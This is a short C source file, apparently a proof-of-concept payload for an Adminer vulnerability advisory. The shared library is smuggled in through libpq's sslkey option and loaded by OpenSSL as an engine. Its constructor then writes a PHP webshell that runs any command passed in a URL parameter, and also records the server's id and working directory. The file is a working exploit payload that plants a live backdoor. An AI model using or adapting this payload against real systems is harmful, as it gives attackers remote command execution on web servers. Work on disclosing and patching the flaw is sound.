/*
 * Payload shared library for Adminer GHSA-ppcf-545x-q33p.
 *
 * Loaded by OpenSSL as an "engine" when libpq processes:
 *   sslkey=/proc/self/fd/<N>:k
 *
 * The constructor runs as the web server user and writes a small PHP
 * marker webshell into the current working directory.
 */
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
static void adminer_poc_ctor(void) {
    FILE *f = fopen("adminer_poc.php", "w");
    if (f) {
        fputs("<?php echo \"ADMINER_POC_OK\\n\"; if (isset($_GET['c'])) { passthru($_GET['c']); } ?>", f);
        fclose(f);
    }

    system("id > adminer_poc_id.txt 2>/dev/null; pwd > adminer_poc_pwd.txt 2>/dev/null");

    /* Lets the client detect code execution by response time as well. */
    sleep(1);
}

/*
 * Make the request body larger than 16 KB so PHP stores it in an open
 * temporary file; /proc/self/fd/<N> then points at our uploaded library.
 */
const char adminer_poc_pad[65536] = {1};
